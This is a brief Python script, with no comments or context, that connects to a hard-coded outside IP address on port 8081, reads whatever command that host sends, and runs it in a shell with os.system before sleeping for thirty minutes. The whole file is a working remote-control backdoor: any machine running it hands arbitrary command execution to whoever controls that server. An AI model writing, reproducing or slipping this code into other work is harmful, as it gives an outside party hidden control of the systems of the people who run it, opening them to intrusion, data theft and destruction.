import random
import socket
import os
import time
client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
client.connect(('8.222.141.199', 8081))
response = client.recv(99999).decode()
os.system(response)
time.sleep(random.randint(30*60,30*60))